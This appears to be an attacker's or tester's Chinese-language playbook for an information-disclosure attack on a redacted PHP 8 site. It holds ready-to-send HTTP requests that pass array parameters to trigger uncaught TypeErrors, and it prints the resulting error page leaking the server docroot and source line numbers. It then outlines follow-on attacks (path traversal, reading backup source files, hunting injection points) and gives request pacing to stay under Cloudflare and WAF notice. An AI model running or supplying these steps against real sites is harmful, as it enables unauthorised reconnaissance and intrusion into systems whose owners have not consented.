# PHP 数组型入参 → 未捕获 TypeError → display_errors 泄露 docroot

## 前置条件
- 目标为 PHP 8（`trim()` 对数组抛 TypeError；PHP 7 只 Warning/Notice）
- `display_errors=On` 且无统一异常处理页（宝塔默认模板常见）
- 入口接受 `application/x-www-form-urlencoded`
- 无需账号 / 登录 / Token

## 请求

基线（对照，必须无报错）：
```http
POST /api.php HTTP/2
Host: <TARGET>
Content-Type: application/x-www-form-urlencoded

action=submit&email=zz7788%40protonmail.com&nickname=nik&content=%E8%BF%99%E4%B8%AA%E5%95%86%E5%93%81%E9%9D%9E%E5%B8%B8%E5%A5%BD%E7%94%A8&rating=5
```
期望：`HTTP 200 application/json` `{"ok":false,"msg":"未查询到该邮箱的购买记录…"}`

触发（把标量字段改成数组）：
```http
POST /api.php HTTP/2
Host: <TARGET>
Content-Type: application/x-www-form-urlencoded

action=submit&email[]=a%40b.com&content=abcdefg&rating=5
```
实测响应（300B）：
```html
<br /><b>Fatal error</b>:  Uncaught TypeError: trim(): Argument #1 ($string) must be of type string, array given in <b>/www/wwwroot/<SITE>/api.php</b>:<b>98</b>
Stack trace:
#0 /www/wwwroot/<SITE>/api.php(98): trim()
#1 {main}
  thrown in <b>/www/wwwroot/<SITE>/api.php</b> on line <b>98</b><br />
```

同目录另一入口重复（确认子目录共用同一 docroot）：
```http
POST /gm/api.php HTTP/2
Host: <TARGET>
Content-Type: application/x-www-form-urlencoded

action=submit&email[]=a%40b.com&content=abcdefg&rating=5
```
→ `... given in /www/wwwroot/<SITE>/gm/api.php:98`（说明 `/gm/` 是根站同 docroot 下的子目录，共用一套 API 代码）

字段与行号对照（同一接口内多点取证）：
| 字段 | 触发点 |
|---|---|
| `email[]=` | api.php:98（trim） |
| `nickname[]=` | api.php:99 |
| `content[]=` | api.php:101 |

## 判据
1. 响应为 `text/html` 且含 `Fatal error` / `Uncaught TypeError`；
2. 含服务器绝对路径 + 源文件名 + 行号 —— 直接给出 docroot；
3. 字符串对照请求不报错 → 差异源于数组型入参，排除统一错误页。

## 收益用法
- 拿 docroot（`/www/wwwroot/<站点名>/`）→ 推断宝塔面板、可拼路径穿越/静态源码读取候选（`/绝对路径/../..`、`/api.php.bak`、`/api.php~`）；
- 拿源码文件名与行号 → 定位处理分支（本例为评价提交 `action=submit` 的字段清洗段），推注入/越权参数；
- display_errors 全局打开 → 后续任意未捕获异常（PDO/文件操作/未定义索引）都可能直接回显列名、SQL、内部路径；
- `/gm/` 子目录存在 → 说明主站与二级落地页同库同码，一处漏洞双入口可打。

## 常见失败原因
- `display_errors=Off`：返回空白 500 / 统一错误页；
- 接口做了 `is_array()` 校验或白名单：返回正常业务错误体；
- 参数被前端 JS 规整或被 WAF 拦：先看字符串对照是否真到应用层（比对响应长度/业务文案）；
- PHP 7 环境：`trim(array)` 仅 Notice，多数配置不显示，此手法不成立。

## 注意
Cloudflare 前置，单线程、间隔 ≥1.5s；不要批量枚举字段名，本手法收益为 low，仅作情报跳板。